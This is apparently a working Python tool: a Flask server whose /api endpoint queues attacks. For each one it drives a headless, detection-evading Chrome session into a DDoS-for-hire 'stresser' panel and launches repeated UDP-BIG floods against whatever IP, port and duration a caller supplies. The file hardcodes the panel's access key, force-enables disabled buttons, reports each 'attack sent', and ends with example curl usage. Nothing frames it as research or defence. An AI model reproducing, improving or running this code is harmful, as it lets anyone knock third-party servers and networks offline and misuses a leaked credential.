from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys

app = Flask(__name__)
task_queue = queue.Queue()

# --- CONFIG ---
BASE_URL = "https://retrostress.net"
ACCESS_KEY = "46005d16f78b4a149163a654e0bfc4634b94c68940fb43cfb84730b7cab6c119"  # UPDATED

def setup_browser():
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    chrome_options.add_argument("--disable-gpu")
    
    driver = webdriver.Chrome(service=Service(ChromeDriverManager().install()), options=chrome_options)
    return driver

driver = setup_browser()
wait = WebDriverWait(driver, 30)

def init_session():
    print("[*] Initializing Session with NEW Access Key...")
    driver.get(f"{BASE_URL}/auth")
    time.sleep(5)
    
    try:
        # Enter access key
        key_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        key_input.clear()
        key_input.send_keys(ACCESS_KEY)
        print("[+] New access key entered")
        time.sleep(2)
        
        # Click login
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        print("[+] Login clicked")
        
        # Wait for dashboard
        time.sleep(10)
        
        # Check if login successful
        if "/dashboard" in driver.current_url:
            print("[+] Login successful!")
            driver.get(f"{BASE_URL}/panel")
            time.sleep(5)
            print("[+] Panel loaded")
            return True
        else:
            print(f"[-] Current URL: {driver.current_url}")
            return False
            
    except Exception as e:
        print(f"[-] Init Error: {e}")
        return False

def worker():
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print(f"\n[*] Attacking: {target_ip}:{target_port} for {total_time}s")
        
        try:
            # Refresh panel
            driver.get(f"{BASE_URL}/panel")
            time.sleep(5)
            
            # Remove overlays
            driver.execute_script("""
                var overlays = document.querySelectorAll('.mud-overlay');
                overlays.forEach(el => el.remove());
            """)
            time.sleep(1)
            
            # Find and fill IP
            ip_input = driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
            ip_input.clear()
            ip_input.send_keys(target_ip)
            print(f"[+] IP: {target_ip}")
            
            # Find and fill Port
            port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
            port_input.clear()
            port_input.send_keys(str(target_port))
            print(f"[+] Port: {target_port}")
            
            time.sleep(2)
            
            # Select UDP
            udp_btn = driver.find_element(By.XPATH, "//button[contains(text(), 'UDP')]")
            driver.execute_script("arguments[0].click();", udp_btn)
            print("[+] Protocol: UDP")
            
            time.sleep(2)
            
            # Select UDP-BIG method
            method_input = driver.find_element(By.CSS_SELECTOR, ".method-autocomplete input")
            method_input.clear()
            method_input.send_keys("UDP-BIG")
            time.sleep(1)
            method_input.send_keys(Keys.ENTER)
            print("[+] Method: UDP-BIG")
            
            time.sleep(2)
            
            # Calculate rounds (30 seconds each)
            rounds = max(1, int(int(total_time) / 30))
            
            for i in range(rounds):
                print(f"[*] Round {i+1}/{rounds}")
                
                # Remove overlays before click
                driver.execute_script("""
                    var overlays = document.querySelectorAll('.mud-overlay');
                    overlays.forEach(el => el.remove());
                """)
                time.sleep(1)
                
                # Find and click execute button
                execute_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
                
                # Enable button if disabled
                driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
                time.sleep(0.5)
                
                # Click
                driver.execute_script("arguments[0].click();", execute_btn)
                print(f"[+] Attack sent for round {i+1}")
                
                # Wait for attack to register
                time.sleep(3)
                
                # Check if attack shows in active tests
                page_source = driver.page_source
                if "ACTIVE TESTS (1)" in page_source or "ACTIVE TESTS (2)" in page_source:
                    print("[+] Attack confirmed on panel!")
                else:
                    print("[!] Check panel - attack may not have registered")
                
                if i < rounds - 1:
                    print("[*] Waiting 30 seconds...")
                    time.sleep(30)
                    
        except Exception as e:
            print(f"[-] Error: {e}")
            
        task_queue.task_done()
        print("[*] Task complete\n")

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    if not all([ip, port, requested_time]):
        return jsonify({
            "status": "error",
            "message": "Missing parameters. Use: ?ip=IP&port=PORT&time=SECONDS"
        }), 400
    
    # Validate
    try:
        port_int = int(port)
        time_int = int(requested_time)
        if port_int < 1 or port_int > 65535:
            return jsonify({"status": "error", "message": "Invalid port"}), 400
        if time_int < 1:
            return jsonify({"status": "error", "message": "Invalid time"}), 400
    except:
        return jsonify({"status": "error", "message": "Port and time must be numbers"}), 400
    
    # Add to queue
    task_queue.put((ip, port, requested_time))
    rounds = max(1, int(requested_time) // 30)
    
    return jsonify({
        "status": "success",
        "message": "Attack added to queue",
        "ip": ip,
        "port": port,
        "duration": int(requested_time),
        "rounds": rounds,
        "total_seconds": rounds * 30,
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize(),
        "access_key_updated": True
    })

@app.route('/status', methods=['GET'])
def status():
    return jsonify({
        "queue_size": task_queue.qsize(),
        "is_running": True
    })

if __name__ == "__main__":
    print("="*60)
    print("RETROSTRESS API - UPDATED ACCESS KEY")
    print("="*60)
    print(f"[*] Access Key: {ACCESS_KEY[:20]}...")
    print("="*60)
    
    # Initialize
    if not init_session():
        print("[-] Failed to initialize. Check your access key.")
        sys.exit(1)
    
    # Start worker
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY!")
    print("[+] Server running on http://0.0.0.0:5001")
    print("\n📡 Example Usage:")
    print("   curl 'http://localhost:5001/api?ip=1.2.3.4&port=80&time=60'")
    print("   curl 'http://localhost:5001/health'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)